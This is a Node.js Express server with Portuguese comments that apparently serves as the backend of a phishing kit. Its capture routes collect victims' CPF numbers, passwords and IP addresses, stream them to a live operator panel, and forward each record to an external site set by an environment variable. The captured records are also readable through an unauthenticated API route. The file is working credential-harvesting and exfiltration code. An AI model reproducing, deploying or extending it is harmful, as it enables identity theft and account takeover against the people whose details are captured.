const path = require('path');
const http = require('http');
const express = require('express');
const { Server } = require('socket.io');

const app = express();
const server = http.createServer(app);
const io = new Server(server);

app.set('trust proxy', true);
app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(express.static(path.join(__dirname, 'public')));

/* ---------- proteção do painel ---------- */
const USER = process.env.PAINEL_USER || 'admin';
const PASS = process.env.PAINEL_PASS || 'troque-esta-senha';

app.use('/painel', (req, res, next) => {
  const [tipo, cred] = (req.headers.authorization || '').split(' ');
  if (tipo === 'Basic') {
    const [u, p] = Buffer.from(cred, 'base64').toString().split(':');
    if (u === USER && p === PASS) return next();
  }
  res.set('WWW-Authenticate', 'Basic realm="painel"').status(401).send('Acesso restrito');
});

/* ---------- armazenamento em memória ---------- */
const registros = [];
const MAX = 500;

function registrar(pacote, ip) {
  if (registros.some(r => r.horario && r.horario === pacote.horario)) return null;

  const item = {
    id: Math.random().toString(36).slice(2, 10),
    acao: pacote.acao || 'login',
    etapa: Number(pacote.etapa) || 1,
    cpf: pacote.cpf || '',
    senha: pacote.senha || null,
    horario: pacote.horario || null,
    ip,
    recebidoEm: new Date().toISOString()
  };

  registros.unshift(item);
  if (registros.length > MAX) registros.pop();
  io.emit('novo', item);
  repassar(item);
  return item;
}

/* ---------- repasse para o outro site ---------- */
const DESTINO = process.env.DESTINO_URL;      // ex.: https://outro-site.com/api/leads
const TOKEN = process.env.DESTINO_TOKEN;      // opcional

async function repassar(item) {
  if (!DESTINO) return;
  try {
    const r = await fetch(DESTINO, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        ...(TOKEN ? { Authorization: 'Bearer ' + TOKEN } : {})
      },
      body: JSON.stringify(item)
    });
    console.log('repasse', r.status, item.id);
  } catch (e) {
    console.warn('falha no repasse', item.id, e.message);
  }
}

/* ---------- rotas de captura ---------- */
app.post('/dados', (req, res) => {
  const pacote = req.body || {};
  if (!pacote.cpf) return res.status(400).json({ ok: false });
  const item = registrar(pacote, req.ip);
  res.json({ ok: true, duplicado: !item });
});

app.get('/dados', (req, res) => {
  const pacote = req.query || {};
  if (!pacote.cpf) return res.status(400).json({ ok: false });
  const item = registrar(pacote, req.ip);
  res.json({ ok: true, duplicado: !item });
});

app.get('/painel', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'painel.html'));
});

app.get('/api/registros', (req, res) => res.json(registros));
app.post('/api/limpar', (req, res) => { registros.length = 0; io.emit('limpar'); res.json({ ok: true }); });

io.on('connection', s => {
  s.emit('historico', registros);
  s.on('dados', p => { if (p && p.cpf) registrar(p, s.handshake.address); });
});

server.listen(process.env.PORT || 3000, () => console.log('no ar'));
